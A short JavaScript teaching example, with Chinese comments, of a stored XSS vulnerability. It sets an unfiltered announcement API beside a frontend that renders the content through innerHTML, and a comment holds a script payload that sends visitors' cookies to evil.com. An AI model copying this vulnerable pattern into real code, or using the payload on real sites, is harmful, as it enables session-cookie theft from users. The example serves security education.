// Stored XSS 攻擊範例
// 攻擊者把惡意程式碼存進資料庫，之後每個看到這筆資料的人都會受害

// 後端 API（危險的寫法）
app.post("/api/announcements", (req, res) => {
  const { content } = req.body
  // 直接存入資料庫，沒有做任何過濾
  db.query("INSERT INTO announcements (content) VALUES (?)", [content])
})

// 前端顯示
const announcement = await fetch("/api/announcements/latest").then((r) =>
  r.json()
)
document.getElementById("announcement").innerHTML = announcement.content

// 攻擊方式：
// 攻擊者發布一則公告，內容是：
// <script>document.location='https://evil.com/steal?cookie='+document.cookie</script>
// 所有看到這則公告的人，cookie 都會被傳到攻擊者的伺服器
